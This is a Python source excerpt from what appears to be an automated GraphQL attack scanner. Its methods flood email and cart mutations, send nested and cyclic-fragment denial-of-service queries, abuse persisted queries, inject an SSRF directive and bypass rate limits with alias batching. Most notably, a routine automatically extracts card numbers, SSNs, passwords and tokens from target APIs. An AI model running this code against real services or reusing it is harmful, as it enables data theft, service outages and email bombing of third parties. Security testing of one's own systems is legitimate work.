                        f"without lockout/captcha/rate-limit indicators"
                    ),
                )

        return None

    async def _test_unauthenticated_resource_creation(
        self, url: str, session: aiohttp.ClientSession, schema_data: dict,
    ) -> List[GraphQLResult]:
        """Detect unauthenticated resource creation and flood-prone mutations."""
        results: List[GraphQLResult] = []
        mutations = schema_data.get("operation_fields", {}).get("mutations", [])
        if not mutations:
            return results

        creation_candidates = [
            m for m in mutations
            if re.search(
                r"(create|register|signup|subscribe|newsletter|contact|"
                r"forgot|reset|cart|checkout|order|additem|addtocart)",
                m.get("name", ""),
                re.I,
            )
        ]
        if not creation_candidates:
            return results

        for field_obj in creation_candidates[:4]:
            fname = field_obj.get("name", "")
            probe = self._build_operation_query(field_obj, "mutation", nonce=secrets.token_hex(3))
            status, data, body = await self._send_gql_with_status(url, session, {"query": probe})
            if status == 0:
                continue

            success_without_auth = (
                status in (200, 201)
                and data is not None
                and bool((data.get("data") or {}).get(fname))
                and not self._has_auth_error(data, body)
            )
            if success_without_auth:
                results.append(GraphQLResult(
                    url=url,
                    vulnerable=True,
                    technique="GraphQL unauthenticated resource creation",
                    confidence=0.86,
                    details=f"Mutation '{fname}' returned data without auth error",
                ))

            # Flood probe for email-bomb/cart-flood style mutations
            if self.check_mutation_flood and re.search(r"(newsletter|subscribe|forgot|reset|cart|checkout|order|addtocart)", fname, re.I):
                limited = 0
                processed = 0
                for i in range(self.probe_burst_flood):
                    q = self._build_operation_query(field_obj, "mutation", nonce=f"flood{i}{secrets.token_hex(1)}")
                    s, d, b = await self._send_gql_with_status(url, session, {"query": q})
                    if s == 0:
                        continue
                    if self._is_rate_limited(s, d, b):
                        limited += 1
                    elif s in (200, 201, 400):
                        processed += 1

                flood_processed_threshold = max(3, self.probe_burst_flood - 1)
                if processed >= flood_processed_threshold and limited == 0:
                    results.append(GraphQLResult(
                        url=url,
                        vulnerable=True,
                        technique="GraphQL mutation flood vector (email/cart)",
                        confidence=0.79,
                        details=(
                            f"Mutation '{fname}' handled {processed}/{self.probe_burst_flood} burst requests with no throttling "
                            f"(email bombing/cart flooding risk)"
                        ),
                    ))

        return results

    # ═══════════════════════════════════════════════════════════════
    #   v5.0 ENHANCED: NESTED QUERY DoS DETECTION
    # ═══════════════════════════════════════════════════════════════

    async def _test_nested_dos(
        self, url: str, session: aiohttp.ClientSession, schema_data: Optional[dict]
    ) -> Optional[GraphQLResult]:
        """Test for nested/recursive query DoS vulnerability.
        
        Many GraphQL APIs allow deeply nested queries that cause
        exponential resource consumption (e.g., user→friends→friends→...).
        """
        # Try to find recursive type relationships from schema
        recursive_fields = []
        if schema_data:
            type_names = set(schema_data.get("type_names", []))
            # Common recursive patterns
            recursive_candidates = [
                ("User", "friends"),
                ("User", "followers"),
                ("User", "following"),
                ("Post", "comments"),
                ("Comment", "replies"),
                ("Category", "children"),
                ("Node", "children"),
                ("Organization", "members"),
                ("Team", "members"),
            ]
            for type_name, field_name in recursive_candidates:
                if type_name in type_names:
                    recursive_fields.append((type_name, field_name))

        # Fallback: try common nested patterns even without schema
        if not recursive_fields:
            recursive_fields = [
                ("User", "friends"),
                ("User", "followers"),
                ("Post", "comments"),
            ]

        # Build deeply nested query (depth 7)
        for type_name, field_name in recursive_fields[:3]:
            # Build nested query: { users { friends { friends { friends { ... } } } } }
            query_root = type_name.lower() + "s"
            inner = "id"
            for _ in range(7):
                inner = f"{field_name} {{ {inner} }}"
            query = f"{{ {query_root} {{ {inner} }} }}"

            try:
                start = time.monotonic()
                resp = await self._send_gql(url, session, {"query": query})
                elapsed = time.monotonic() - start

                if resp:
                    body_str = json.dumps(resp).lower()
                    
                    # Check for DoS indicators
                    if elapsed > 5.0:
                        return GraphQLResult(
                            url=url,
                            vulnerable=True,
                            technique="GraphQL nested query DoS",
                            confidence=0.80,
                            details=f"Nested depth-7 query took {elapsed:.1f}s — DoS vector",
                        )
                    
                    # Check for depth limit error (good — means protection exists)
                    depth_limited = any(
                        kw in body_str
                        for kw in ["depth", "complexity", "too many", "max depth",
                                   "query is too complex", "exceeds maximum"]
                    )
                    if depth_limited:
                        continue  # Protected, try next pattern

                    # If query executed successfully with data, it's vulnerable
                    if resp.get("data") and not resp.get("errors"):
                        return GraphQLResult(
                            url=url,
                            vulnerable=True,
                            technique="GraphQL nested query DoS",
                            confidence=0.70,
                            details=f"Depth-7 nested query accepted (no depth limit)",
                        )
            except asyncio.TimeoutError:
                # Timeout itself may indicate DoS worked
                return GraphQLResult(
                    url=url,
                    vulnerable=True,
                    technique="GraphQL nested query DoS",
                    confidence=0.75,
                    details="Deeply nested query caused timeout — DoS vector confirmed",
                )
            except Exception as e:
                logger.debug(f"Nested DoS test error: {e}")

        return None

    # ═══════════════════════════════════════════════════════════════
    #   v5.0 ENHANCED: PERSISTED QUERY / APQ ABUSE
    # ═══════════════════════════════════════════════════════════════

    async def _test_apq_abuse(
        self, url: str, session: aiohttp.ClientSession,
    ) -> Optional[GraphQLResult]:
        """Test Automatic Persisted Queries (APQ) for cache poisoning / query smuggling.
        
        APQ allows clients to register queries by hash. If the server
        supports APQ without allowlisting, attackers can register arbitrary
        queries and invoke them by hash.
        """

        # Step 1: Check if APQ is supported by sending a hash-only request
        test_query = "{ __typename }"
        query_hash = hashlib.sha256(test_query.encode()).hexdigest()

        # APQ probe: send hash without query
        apq_probe = {
            "extensions": {
                "persistedQuery": {
                    "version": 1,
                    "sha256Hash": query_hash,
                }
            }
        }
        resp = await self._send_gql(url, session, apq_probe)
        if not resp:
            return None

        errors = resp.get("errors", [])
        # If server responds with "PersistedQueryNotFound", APQ is supported
        apq_supported = any(
            "PersistedQueryNotFound" in (e.get("message", "") + e.get("extensions", {}).get("code", ""))
            for e in errors
        )

        if not apq_supported:
            # Also check if query was already cached and returned data
            if resp.get("data"):
                apq_supported = True

        if not apq_supported:
            return None

        # Step 2: Register the query (send hash + query)
        register = {
            "query": test_query,
            "extensions": {
                "persistedQuery": {
                    "version": 1,
                    "sha256Hash": query_hash,
                }
            }
        }
        resp2 = await self._send_gql(url, session, register)
        if resp2 and resp2.get("data"):
            # Step 3: Verify the hash works alone now
            resp3 = await self._send_gql(url, session, apq_probe)
            if resp3 and resp3.get("data"):
                return GraphQLResult(
                    url=url, vulnerable=True,
                    technique="GraphQL APQ abuse (no allowlist)",
                    confidence=0.75,
                    details="Automatic Persisted Queries accepted without allowlist — "
                            "attackers can register and cache arbitrary queries",
                )

        # Even if registration failed, APQ support is info-worthy
        return GraphQLResult(
            url=url, vulnerable=True,
            technique="GraphQL APQ supported",
            confidence=0.40,
            details="APQ is enabled — check if query allowlisting is enforced",
        )

    # ═══════════════════════════════════════════════════════════════
    #   v5.0 ENHANCED: DIRECTIVE INJECTION
    # ═══════════════════════════════════════════════════════════════

    async def _test_directive_injection(
        self, url: str, session: aiohttp.ClientSession,
    ) -> Optional[GraphQLResult]:
        """Test for directive injection / directive overloading.
        
        Some GraphQL implementations allow custom directives that can
        be abused: @skip, @include for authorization bypass, @deprecated
        for info leak, or custom directives for SSRF/code execution.
        """
        directive_queries = [
            # Authorization bypass via @skip/@include
            {
                "query": '{ __typename @skip(if: false) }',
                "desc": "@skip directive",
            },
            # Try to override auth directives
            {
                "query": '{ user(id: 1) @include(if: true) { id email role } }',
                "desc": "@include auth bypass",
            },
            # Fetch deprecated fields (info leak)
            {
                "query": """
                { __type(name: "User") { 
                    fields(includeDeprecated: true) { 
                        name isDeprecated deprecationReason 
                    } 
                } }
                """,
                "desc": "deprecated field enumeration",
            },
            # Custom directive probe
            {
                "query": '{ __typename @rest(url: "http://127.0.0.1/admin") }',
                "desc": "@rest SSRF directive",
            },
        ]

        for dq in directive_queries:
            resp = await self._send_gql(url, session, {"query": dq["query"]})
            if not resp:
                continue

            has_data = resp.get("data") is not None
            errors = resp.get("errors", [])

            # Deprecated field enumeration success
            if "deprecated" in dq["desc"] and has_data:
                type_data = (resp.get("data") or {}).get("__type", {})
                fields = type_data.get("fields", [])
                deprecated = [f for f in fields if f.get("isDeprecated")]
                if deprecated:
                    names = [f["name"] for f in deprecated[:5]]
                    return GraphQLResult(
                        url=url, vulnerable=True,
                        technique="GraphQL deprecated field enumeration",
                        confidence=0.60,
                        details=f"Deprecated fields found: {', '.join(names)}",
                    )

            # Custom directive accepted (no unknown directive error)
            if "@rest" in dq["desc"] and has_data:
                if not any("unknown directive" in e.get("message", "").lower() for e in errors):
                    return GraphQLResult(
                        url=url, vulnerable=True,
                        technique="GraphQL custom directive injection",
                        confidence=0.70,
                        details=f"Custom {dq['desc']} was processed by the server",
                    )

        return None

    # ═══════════════════════════════════════════════════════════════
    #   v5.0 ENHANCED: FIELD-BY-FIELD INTROSPECTION
    # ═══════════════════════════════════════════════════════════════

    async def _test_partial_introspection(
        self, url: str, session: aiohttp.ClientSession,
    ) -> Optional[GraphQLResult]:
        """Field-by-field introspection when full introspection is disabled.
        
        Even when __schema query is blocked, individual __type queries
        may still work, leaking type info one at a time.
        """
        common_types = [
            "Query", "Mutation", "User", "Admin", "Account",
            "Payment", "Order", "Product", "Token", "Session",
        ]

        leaked_types = []
        for type_name in common_types:
            query = {
                "query": f'{{ __type(name: "{type_name}") {{ name kind fields {{ name type {{ name }} }} }} }}'
            }
            resp = await self._send_gql(url, session, query)
            if resp and resp.get("data", {}).get("__type"):
                type_info = resp["data"]["__type"]
                fields = [f.get("name") for f in (type_info.get("fields") or [])]
                leaked_types.append(f"{type_name}: {', '.join(fields[:5])}")

        if leaked_types:
            return GraphQLResult(
                url=url, vulnerable=True,
                technique="GraphQL partial introspection (per-type)",
                confidence=0.70,
                details=f"__type queries succeed despite introspection block: {'; '.join(leaked_types[:5])}",
                sensitive_types=[t.split(":")[0] for t in leaked_types],
            )

        return None

    # ═══════════════════════════════════════════════════════════════
    #   v7.3: ALIAS-BASED BATCHING ATTACK
    # ═══════════════════════════════════════════════════════════════

    async def _test_alias_batching(
        self, url: str, session: aiohttp.ClientSession,
    ) -> Optional[GraphQLResult]:
        """Test alias-based batching which bypasses array-batch query limits.

        Instead of [{query1}, {query2}] (array batching), uses:
        { a1: __typename  a2: __typename ... a50: __typename }
        Many rate-limiters and batch-query limits only block array batching.
        """
        # Build alias query with 50 aliases
        aliases = " ".join(f"a{i}: __typename" for i in range(50))
        query = {"query": f"{{ {aliases} }}"}

        try:
            data = await self._send_gql(url, session, query)
            if data and "data" in data:
                alias_count = len(data["data"])
                if alias_count >= 25:
                    return GraphQLResult(
                        url=url, vulnerable=True,
                        technique="GraphQL alias-based batching (rate-limit bypass)",
                        confidence=0.80,
                        details=f"Server executed {alias_count} aliased operations in single request "
                                f"— bypasses array-batch limits for brute-force attacks",
                    )
        except Exception as e:
            logger.debug(f"Alias batching test error: {e}")

        return None

    # ═══════════════════════════════════════════════════════════════
    #   v7.3: FRAGMENT SPREAD CYCLE (DoS)
    # ═══════════════════════════════════════════════════════════════

    async def _test_fragment_cycle(
        self, url: str, session: aiohttp.ClientSession,
    ) -> Optional[GraphQLResult]:
        """Test if server is vulnerable to fragment spread cycles.

        Circular fragment references can cause infinite loops in poorly
        implemented GraphQL servers:
        { ...A } fragment A on Query { ...B } fragment B on Query { ...A }
        """

        cycle_query = {
            "query": """
                query CycleTest {
                    ...FragA
                }
                fragment FragA on Query {
                    __typename
                    ...FragB
                }
                fragment FragB on Query {
                    __typename
                    ...FragA
                }
            """
        }

        try:
            t0 = time.monotonic()
            data = await self._send_gql(url, session, cycle_query)
            elapsed = time.monotonic() - t0

            if data:
                errors = data.get("errors", [])
                # If server catches cycle → returns error quickly (good)
                # If it hangs or takes very long → vulnerable to DoS
                if elapsed > 5.0:
                    return GraphQLResult(
                        url=url, vulnerable=True,
                        technique="GraphQL fragment cycle DoS",
                        confidence=0.80,
                        details=f"Cyclic fragment query took {elapsed:.1f}s — "
                                f"server may be vulnerable to infinite-loop DoS",
                    )
                # If no error and data returned → cycle wasn't detected
                if not errors and data.get("data"):
                    return GraphQLResult(
                        url=url, vulnerable=True,
                        technique="GraphQL fragment cycle not blocked",
                        confidence=0.65,
                        details="Cyclic fragment references processed without error",
                    )
        except asyncio.TimeoutError:
            return GraphQLResult(
                url=url, vulnerable=True,
                technique="GraphQL fragment cycle DoS (timeout)",
                confidence=0.85,
                details="Cyclic fragment query caused request timeout — server DoS confirmed",
            )
        except Exception as e:
            logger.debug(f"Fragment cycle test error: {e}")

        return None

    # ═══════════════════════════════════════════════════════════════
    #   v2.0: AUTO-DUMP SENSITIVE TYPES
    # ═══════════════════════════════════════════════════════════════

    async def dump_sensitive_types(
        self, url: str, session: aiohttp.ClientSession, schema_data: dict,
    ) -> List[GraphQLResult]:
        """Auto-query sensitive types discovered via introspection.

        When introspection reveals types/fields matching card, SSN,
        password, token, or secret patterns, build targeted queries
        and attempt to extract actual data.
        """
        results: List[GraphQLResult] = []

        # We need a fresh introspection for field-level detail
        data = await self._send_gql(url, session, INTROSPECTION_QUERY)
        if not data or "data" not in data:
            return results

        schema = data.get("data", {}).get("__schema", {})
        types = schema.get("types", [])
        query_type_name = (schema.get("queryType") or {}).get("name", "Query")

        # Find the Query type to get root-level fields
        query_type = None
        for t in types:
            if t.get("name") == query_type_name:
                query_type = t
                break
        if not query_type:
            return results

        # Build a map of type_name → fields for lookup
        type_map: Dict[str, list] = {}
        sensitive_type_names: set = set()
        for t in types:
            tname = t.get("name", "")
            if tname.startswith("__"):
                continue
            fields = t.get("fields") or []
            type_map[tname] = fields
            # Check if this type has sensitive fields
            for f in fields:
                fname = f.get("name", "").lower()
                if any(s.lower() in fname for s in SENSITIVE_NAMES) or \
                   f.get("name", "") in CARD_FIELD_NAMES:
                    sensitive_type_names.add(tname)

        if not sensitive_type_names:
            return results

        # Find root query fields that return sensitive types
        dumped_data: List[str] = []
        for qfield in (query_type.get("fields") or []):
            qname = qfield.get("name", "")
            ftype = qfield.get("type", {})
            # Unwrap NON_NULL and LIST wrappers
            resolved = ftype
            for _ in range(3):
                inner = resolved.get("ofType")
                if inner:
                    resolved = inner
                else:
                    break
            type_name = resolved.get("name", "")
            if type_name not in sensitive_type_names:
                continue

            # Build query selecting all scalar fields of this sensitive type
            tfields = type_map.get(type_name, [])
            scalar_names = []
            for tf in tfields[:15]:
                tk = tf.get("type", {}).get("kind", "")
                inner_k = (tf.get("type", {}).get("ofType") or {}).get("kind", "")
                if tk in ("SCALAR", "ENUM") or inner_k in ("SCALAR", "ENUM"):
                    scalar_names.append(tf["name"])
            if not scalar_names:
                continue

            select = " ".join(scalar_names)
            # Try with no args first, then with common pagination args
            queries_to_try = [
                f"{{ {qname} {{ {select} }} }}",
                f"{{ {qname}(first: 5) {{ {select} }} }}",
                f"{{ {qname}(limit: 5) {{ {select} }} }}",
            ]

            for q in queries_to_try:
                resp = await self._send_gql(url, session, {"query": q})
                if not resp:
                    continue
                resp_data = resp.get("data", {})
                if not resp_data or not resp_data.get(qname):
                    continue
                raw = resp_data[qname]
                # Could be a list or a single object
                items = raw if isinstance(raw, list) else [raw]
                for item in items[:5]:
                    if not isinstance(item, dict):
                        continue
                    # Check if any sensitive field has actual data
                    for fname_low in SENSITIVE_NAMES | CARD_FIELD_NAMES:
                        for k, v in item.items():
                            if fname_low.lower() in k.lower() and v:
                                dumped_data.append(f"{type_name}.{k}={str(v)[:60]}")
                if dumped_data:
                    break  # Got data, stop trying query variants

            if len(dumped_data) >= 20:
                break  # Enough samples

        if dumped_data:
            results.append(GraphQLResult(
                url=url, vulnerable=True,
                technique="GraphQL sensitive data dump",
                confidence=0.95,
                details=f"Extracted {len(dumped_data)} sensitive fields: {'; '.join(dumped_data[:5])}",
                sensitive_types=list(sensitive_type_names)[:20],
                data_dumped=dumped_data[:50],
            ))

        return results

    # ═══════════════════════════════════════════════════════════════
    #   v2.0: SUBSCRIPTION DoS PROBE
    # ═══════════════════════════════════════════════════════════════

    async def _test_subscription_dos(
        self, url: str, session: aiohttp.ClientSession,
    ) -> Optional[GraphQLResult]:
        """Test for GraphQL subscription abuse via WebSocket.

        Many GraphQL servers expose subscriptions over WS that lack
        rate limiting. Opening many subscriptions can cause DoS.
        Also tests if subscriptions leak sensitive event data.
        """

        # Step 1: Check if subscriptions are advertised
        intro_query = {
            "query": "{ __schema { subscriptionType { name fields { name } } } }"
        }
        resp = await self._send_gql(url, session, intro_query)

        sub_type = None
        sub_fields = []
        if resp and resp.get("data", {}).get("__schema", {}).get("subscriptionType"):
            sub_type = resp["data"]["__schema"]["subscriptionType"]
            sub_fields = [f.get("name", "") for f in (sub_type.get("fields") or [])]

        if not sub_fields:
            # Try common subscription names even without introspection
            sub_fields = ["onMessage", "newMessage", "messageAdded",
                          "orderCreated", "userUpdated", "notification"]

        # Step 2: Try to open WebSocket subscription
        ws_url = url.replace("https://", "wss://").replace("http://", "ws://")
        # GraphQL-ws protocol uses graphql-transport-ws or subscriptions-transport-ws
        subscriptions_opened = 0
        sensitive_sub_fields = []

        try:
            async with session.ws_connect(
                ws_url, ssl=False,
                timeout=aiohttp.ClientWSTimeout(ws_receive=8, ws_close=8),
                protocols=["graphql-transport-ws", "graphql-ws"],
            ) as ws:
                # Send connection_init
                await ws.send_json({"type": "connection_init", "payload": {}})

                # Wait for connection_ack
                try:
                    init_resp = await asyncio.wait_for(ws.receive_json(), timeout=5)
                except Exception:
                    init_resp = {}

                if init_resp.get("type") not in ("connection_ack", "ka"):
                    return None  # WS not a GraphQL subscription endpoint

                # Try subscribing to each field
                for i, field_name in enumerate(sub_fields[:10]):
                    sub_query = {
                        "id": str(i + 1),
                        "type": "subscribe",
                        "payload": {
                            "query": f"subscription {{ {field_name} {{ id }} }}"
                        }
                    }
                    await ws.send_json(sub_query)
                    subscriptions_opened += 1

                    # Check for sensitive field names
                    for s in SENSITIVE_NAMES:
                        if s.lower() in field_name.lower():
                            sensitive_sub_fields.append(field_name)

                # Wait briefly for any data or error
                t0 = time.monotonic()
                got_data = False
                while time.monotonic() - t0 < 3.0:
                    try:
                        msg = await asyncio.wait_for(ws.receive_json(), timeout=1.5)
                        if msg.get("type") in ("next", "data"):
                            got_data = True
                            break
                        if msg.get("type") == "error":
                            break
                    except (asyncio.TimeoutError, Exception):
                        break

                await ws.close()

        except Exception as e:
            logger.debug(f"GraphQL WS subscription test error: {e}")
            # Even if WS fails, report if introspection revealed subscriptions
            if sub_type and sub_fields:
                return GraphQLResult(
                    url=url, vulnerable=True,
                    technique="GraphQL subscriptions exposed",
                    confidence=0.55,
                    details=f"Subscriptions found via introspection: {', '.join(sub_fields[:5])}",
                    sensitive_types=sensitive_sub_fields[:10],
                )
            return None

        if subscriptions_opened > 0:
            details_parts = [f"{subscriptions_opened} subscriptions accepted"]
            if got_data:
                details_parts.append("live data received")
            if sensitive_sub_fields:
                details_parts.append(f"sensitive: {', '.join(sensitive_sub_fields[:3])}")

            return GraphQLResult(
                url=url, vulnerable=True,
                technique="GraphQL subscription DoS / data leak",
                confidence=0.80 if got_data else 0.65,
                details=" | ".join(details_parts) +
                        " — no rate limit on subscriptions = DoS vector",
                sensitive_types=sensitive_sub_fields[:10],
            )

        return None

    # ═══════════════════════════════════════════════════════════════
    #   v2.0: SEVERITY CLASSIFICATION
    # ═══════════════════════════════════════════════════════════════

    @staticmethod
    def classify_severity(result: 'GraphQLResult') -> str:
        """Classify severity based on technique, confidence, and data exposure."""
        tech = result.technique.lower()
        # Critical: data dump, RCE-capable injection, auth bypass with data
        if result.data_dumped:
            return "critical"
        if "sqli" in tech or "injection" in tech:
            if result.confidence >= 0.80:
                return "critical"
            return "high"
        if "idor" in tech and "privilege" in tech:
            return "critical"
        if "mutation idor" in tech:
            return "high"
        if "unauthenticated resource creation" in tech:
            return "critical"
        if "missing rate limit" in tech or "brute-force" in tech or "credential stuffing" in tech:
            return "high"
        if "email enumeration" in tech:
            return "medium"
        if "flood vector" in tech:
            return "high"
        # High: introspection with sensitive types, subscription data leak
        if "introspection" in tech and result.sensitive_types:
            return "high"
        if "subscription" in tech and result.sensitive_types:
            return "high"
        if "sensitive data" in tech:
            return "critical"
        # Medium: DoS vectors, batch abuse, APQ
        if "dos" in tech or "cycle" in tech or "batch" in tech:
            return "medium"
        if "apq" in tech:
            return "medium"
        # Low: info leaks
        if "suggestion" in tech or "deprecated" in tech or "partial" in tech:
            return "low"
        # Default based on confidence
        if result.confidence >= 0.80:
            return "high"
        if result.confidence >= 0.60:
            return "medium"
        return "low"
